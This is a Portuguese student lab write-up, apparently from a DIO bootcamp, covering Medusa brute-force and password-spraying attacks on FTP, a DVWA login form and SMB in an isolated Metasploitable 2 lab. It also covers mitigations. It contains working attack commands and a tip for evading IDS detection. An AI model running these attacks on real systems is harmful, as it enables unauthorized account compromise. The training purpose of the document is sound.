# Laboratório de Força Bruta com Medusa — Kali Linux + Metasploitable 2 + DVWA

> Projeto prático desenvolvido para o desafio **"Explorando vulnerabilidades com Kali Linux"** da DIO.
> Objetivo: simular ataques de força bruta em um ambiente **isolado e controlado**, entender como eles funcionam e documentar medidas de mitigação.

⚠️ **Aviso legal/ético:** todos os testes aqui foram feitos exclusivamente contra máquinas virtuais vulneráveis de propósito didático (**Metasploitable 2** e **DVWA**), em **rede interna isolada (host-only)**, sem acesso à internet ou a qualquer sistema de terceiros. Técnicas de força bruta **nunca** devem ser aplicadas contra sistemas sem autorização explícita por escrito.

---

## Índice

1. [Arquitetura do laboratório](#arquitetura-do-laboratório)
2. [Preparação do ambiente](#preparação-do-ambiente)
3. [Reconhecimento com Nmap](#reconhecimento-com-nmap)
4. [Wordlists utilizadas](#wordlists-utilizadas)
5. [Ataque 1 — Força bruta em FTP](#ataque-1--força-bruta-em-ftp)
6. [Ataque 2 — Força bruta em formulário web (DVWA)](#ataque-2--força-bruta-em-formulário-web-dvwa)
7. [Ataque 3 — Password spraying em SMB](#ataque-3--password-spraying-em-smb)
8. [Resultados e validação de acesso](#resultados-e-validação-de-acesso)
9. [Recomendações de mitigação](#recomendações-de-mitigação)
10. [Principais aprendizados](#principais-aprendizados)
11. [Referências](#referências)

---

## Arquitetura do laboratório

| Máquina            | Função                          | IP (rede interna) | Sistema          |
|---------------------|---------------------------------|--------------------|------------------|
| Kali Linux          | Máquina atacante                | 192.168.56.10      | Kali Linux 2024.x|
| Metasploitable 2    | Alvo vulnerável (FTP, SMB, Web) | 192.168.56.20      | Ubuntu 8.04 (base)|
| DVWA (pode rodar na própria Metasploitable 2 ou em VM separada) | Alvo web vulnerável | 192.168.56.20 | PHP/MySQL |

**Rede:** configurada como *Host-only Adapter* no VirtualBox, isolando completamente o laboratório da rede física/internet.

```
[ Kali Linux ] ---- rede host-only (vboxnet0) ---- [ Metasploitable 2 + DVWA ]
 192.168.56.10                                          192.168.56.20
```

### Por que rede host-only?

- Garante que nenhum pacote de ataque saia para a internet ou para a rede local real;
- Evita riscos legais e éticos;
- Simula um ambiente de laboratório fechado, como em certificações (ex: OSCP, PNPT).

---

## Preparação do ambiente

1. Criar as duas VMs no VirtualBox (Kali Linux e Metasploitable 2);
2. Em **Configurações de Rede** de ambas, selecionar **Host-only Adapter**;
3. Confirmar conectividade:

```bash
# No Kali
ping 192.168.56.20
```

4. No Metasploitable 2, os serviços vulneráveis (FTP, SSH, SMB, DVWA via Apache) já vêm habilitados por padrão.
5. Caso use DVWA separado, configurar o nível de segurança da aplicação como **low** (Menu "DVWA Security") para reproduzir o cenário proposto.

---

## Reconhecimento com Nmap

Antes de qualquer ataque, é fundamental mapear os serviços expostos:

```bash
nmap -sV -p- 192.168.56.20
```

Saída esperada (resumida):

```
21/tcp   open  ftp     vsftpd 2.3.4
22/tcp   open  ssh     OpenSSH 4.7p1
139/tcp  open  netbios-ssn Samba smbd 3.X
445/tcp  open  netbios-ssn Samba smbd 3.X
80/tcp   open  http    Apache httpd 2.2.8
```

Esse levantamento orienta quais módulos do Medusa serão usados (`ftp`, `http-form`, `smbnt`).

---

## Wordlists utilizadas

Para fins didáticos, foram usadas wordlists pequenas e simples (ver pasta [`/wordlists`](./wordlists)):

- `usuarios.txt` — nomes de usuário comuns de sistemas Linux/Metasploitable;
- `senhas.txt` — senhas fracas/comuns, incluindo a senha correta do Metasploitable 2 (`msfadmin`) para demonstrar o sucesso do ataque.

> Em um cenário real de pentest, usam-se wordlists maiores como `rockyou.txt` (já incluso no Kali em `/usr/share/wordlists/`).

---

## Ataque 1 — Força bruta em FTP

Serviço: **vsftpd 2.3.4** na porta 21.

```bash
medusa -h 192.168.56.20 -U wordlists/usuarios.txt -P wordlists/senhas.txt -M ftp
```

Parâmetros:
- `-h` → host alvo
- `-U` → lista de usuários
- `-P` → lista de senhas
- `-M` → módulo (protocolo) a ser usado

**Resultado esperado:** Medusa reporta a combinação válida, por exemplo:

```
ACCOUNT FOUND: [ftp] Host: 192.168.56.20 User: msfadmin Password: msfadmin [SUCCESS]
```

---

## Ataque 2 — Força bruta em formulário web (DVWA)

Módulo: `http-form`, usado para ataques de login em formulários web.

1. Identificar os campos do formulário de login do DVWA (via "inspecionar elemento" ou Burp Suite):
   - Campo de usuário: `username`
   - Campo de senha: `password`
   - Campo de token CSRF (se o nível de segurança exigir): `user_token`
   - Mensagem de erro ao falhar: `"Login failed"`

2. Comando Medusa:

```bash
medusa -h 192.168.56.20 -U wordlists/usuarios.txt -P wordlists/senhas.txt \
  -M http -m DIR:/dvwa/login.php -m FORM:"username=&password=&Login=Login" \
  -m DENY-SIGNAL:"Login failed"
```

> Observação: a sintaxe exata do módulo `http` do Medusa varia conforme a versão; alternativamente, para formulários com token CSRF (nível *medium/high* do DVWA), recomenda-se usar **Hydra** ou um script Python customizado, já que o Medusa tem suporte limitado a tokens dinâmicos. Documentar essa limitação também é parte do aprendizado.

**Mitigação testada:** ao alternar o DVWA para nível de segurança **medium**, o token CSRF invalida tentativas repetidas sem renovação de sessão, dificultando o ataque automatizado — evidência prática de como uma medida simples de segurança reduz a superfície de ataque.

---

## Ataque 3 — Password spraying em SMB com enumeração de usuários

### 3.1 Enumeração de usuários via SMB

```bash
enum4linux -U 192.168.56.20
```

ou, com ferramentas mais atuais:

```bash
smbclient -L //192.168.56.20/ -N
```

Isso retorna uma lista de usuários válidos do sistema, que alimenta a wordlist de usuários (`usuarios.txt`).

### 3.2 Password spraying

Diferente do brute force tradicional (muitas senhas por usuário), o **password spraying** testa **poucas senhas comuns contra muitos usuários**, evitando bloqueios por tentativas excessivas:

```bash
medusa -h 192.168.56.20 -U wordlists/usuarios.txt -p "123456" -M smbnt
```

ou testando uma pequena lista de senhas comuns contra todos os usuários:

```bash
medusa -h 192.168.56.20 -U wordlists/usuarios.txt -P wordlists/senhas_spray.txt -M smbnt -t 1
```

> `-t 1` limita o número de tentativas paralelas, reduzindo o "ruído" do ataque — técnica usada por atacantes reais para evitar detecção por SIEM/IDS.

---

## Resultados e validação de acesso

Após encontrar credenciais válidas, a validação foi feita:

- **FTP:** login manual via `ftp 192.168.56.20` confirmando acesso com as credenciais encontradas;
- **DVWA:** login no navegador com o usuário/senha identificados pelo Medusa;
- **SMB:** acesso aos compartilhamentos via `smbclient //192.168.56.20/share -U usuario`.

*(Capturas de tela de cada etapa estão na pasta [`/images`](./images), caso adicionadas.)*

---

## Recomendações de mitigação

| Vetor | Recomendação |
|-------|--------------|
| FTP | Desabilitar FTP anônimo/sem criptografia; preferir SFTP; bloquear IP após N tentativas falhas (fail2ban) |
| Login Web (DVWA) | Implementar CAPTCHA, limitar tentativas por IP/usuário, usar tokens CSRF válidos por sessão, MFA |
| SMB | Desabilitar protocolos SMBv1, aplicar política de bloqueio de conta, segmentar rede, usar senhas fortes e únicas |
| Geral | Monitoramento com IDS/IPS (ex: Snort, Suricata), alertas de múltiplas tentativas de login, políticas de senha forte, autenticação multifator (MFA) em todos os serviços críticos |

---

## Principais aprendizados

- Força bruta tradicional x password spraying: estratégias diferentes para evitar bloqueio de conta;
- A importância da enumeração (Nmap, enum4linux) antes de qualquer ataque direcionado;
- Limitações de ferramentas como Medusa contra proteções modernas (tokens CSRF, rate limiting);
- Como pequenas mudanças de configuração (nível de segurança do DVWA, fail2ban, MFA) neutralizam ataques automatizados simples;
- A importância de testar apenas em ambientes controlados e autorizados.

---

## Referências

- [Medusa – Documentação oficial](http://www.foofus.net/jmk/medusa/medusa.html)
- [Kali Linux – Site Oficial](https://www.kali.org)
- [DVWA – Damn Vulnerable Web Application](http://www.dvwa.co.uk/)
- [Nmap – Manual Oficial](https://nmap.org/book/)
- [Metasploitable 2 – Documentação](https://docs.rapid7.com/metasploit/metasploitable-2/)

---

Projeto desenvolvido como parte do bootcamp/trilha de segurança da [DIO](https://www.dio.me).
